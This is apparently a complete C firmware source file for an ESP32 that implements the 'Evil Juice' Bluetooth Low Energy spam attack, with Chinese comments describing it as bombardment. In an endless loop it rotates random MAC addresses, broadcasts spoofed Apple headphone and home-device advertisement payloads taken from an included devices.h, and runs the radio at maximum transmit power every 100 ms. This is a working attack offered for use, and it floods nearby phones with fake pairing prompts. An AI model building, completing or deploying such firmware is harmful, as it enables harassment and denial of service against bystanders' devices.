#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "esp_random.h"
#include "esp_bt.h"

// NimBLE Stack
#include "host/ble_hs.h"
#include "host/util/util.h"
#include "services/gap/ble_svc_gap.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"

// 引入数据
#include "devices.h"

static const char *TAG = "EVIL_JUICE";

// 攻击间隔 (Arduino源码是 delayMilliseconds = 50-100)
#define SPAM_INTERVAL_MS 100

// 生成随机静态 MAC 地址 (最高两位必须是 11)
void set_random_mac(void) {
    uint8_t addr[6];
    esp_fill_random(addr, 6);
    addr[5] |= 0xC0; // Static Random Address requirements
    
    int rc = ble_hs_id_set_rnd(addr);
    if (rc != 0) {
        ESP_LOGE(TAG, "Failed to set random address: %d", rc);
    }
}

// 核心轰炸逻辑
void perform_advertising_cycle(void) {
    struct ble_gap_adv_params adv_params;
    int rc;

    // 1. 设置随机 MAC
    set_random_mac();

    // 2. 随机选择设备数据
    // 0 = long (Headphones), 1 = short (Home devices)
    int device_type = esp_random() % 2;
    
    const uint8_t *payload_data;
    size_t payload_len;

    if (device_type == 0) {
        // Headphones (31 bytes)
        int idx = esp_random() % DEVICES_COUNT;
        payload_data = DEVICES[idx];
        payload_len = 31;
    } else {
        // Home Devices (23 bytes)
        int idx = esp_random() % SHORT_DEVICES_COUNT;
        payload_data = SHORT_DEVICES[idx];
        payload_len = 23;
    }

    // 3. 设置广播载荷 (Raw Data)
    rc = ble_gap_adv_set_data(payload_data, payload_len);
    if (rc != 0) {
        ESP_LOGE(TAG, "Set data failed: %d", rc);
        return;
    }

    // 4. 随机选择广播类型 (模仿 Arduino 源码逻辑)
    /*
       0 = ADV_TYPE_IND (Connectable) -> NimBLE: CONN_MODE_UND
       1 = ADV_TYPE_SCAN_IND (Scannable) -> NimBLE: CONN_MODE_NON + DISC_GEN
       2 = ADV_TYPE_NONCONN_IND (Non-Conn) -> NimBLE: CONN_MODE_NON + DISC_NON
    */
    memset(&adv_params, 0, sizeof(adv_params));
    int type_choice = esp_random() % 3;

    if (type_choice == 0) {
        adv_params.conn_mode = BLE_GAP_CONN_MODE_UND;
        adv_params.disc_mode = BLE_GAP_DISC_MODE_GEN;
    } else if (type_choice == 1) {
        // Scannable, Non-Connectable
        adv_params.conn_mode = BLE_GAP_CONN_MODE_NON;
        adv_params.disc_mode = BLE_GAP_DISC_MODE_GEN;
    } else {
        // Non-Connectable, Non-Scannable
        adv_params.conn_mode = BLE_GAP_CONN_MODE_NON;
        adv_params.disc_mode = BLE_GAP_DISC_MODE_NON;
    }

    // 设置广播间隔 (Apple 推荐 20ms 以最大化被发现概率)
    // 32 * 0.625ms = 20ms
    adv_params.itvl_min = 32;
    adv_params.itvl_max = 32;

    // 5. 启动广播
    // 使用 BLE_OWN_ADDR_RANDOM (我们在上面设置了随机MAC)
    rc = ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, 
                           &adv_params, NULL, NULL);
    
    if (rc == 0) {
        // ESP_LOGI(TAG, "Spamming... Type: %d, Len: %d", device_type, payload_len);
    } else {
        ESP_LOGE(TAG, "Start adv failed: %d", rc);
    }
}

// 主轰炸任务
void juice_task(void *param) {
    ESP_LOGI(TAG, "Evil Juice Task Started");
    
    // 设置发射功率到最大 (P9 = +9dBm)
    // ESP32-S3 default is usually P9 (max)
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    while (1) {
        // 停止之前的广播
        ble_gap_adv_stop();
        
        // 执行一轮新的广播
        perform_advertising_cycle();
        
        // 延时 (Arduino delayMilliseconds)
        vTaskDelay(pdMS_TO_TICKS(SPAM_INTERVAL_MS));
    }
}

// NimBLE 初始化回调
void ble_host_task(void *param) {
    nimble_port_run();
    nimble_port_freertos_deinit();
}
void on_sync(void) {
    // 协议栈就绪后，什么都不用做，juice_task 会接管
}

void app_main(void) {
    nvs_flash_init();
    nimble_port_init();
    ble_hs_cfg.sync_cb = on_sync;
    nimble_port_freertos_init(ble_host_task);
    
    // 启动轰炸线程
    xTaskCreate(juice_task, "juice", 4096, NULL, 5, NULL);
}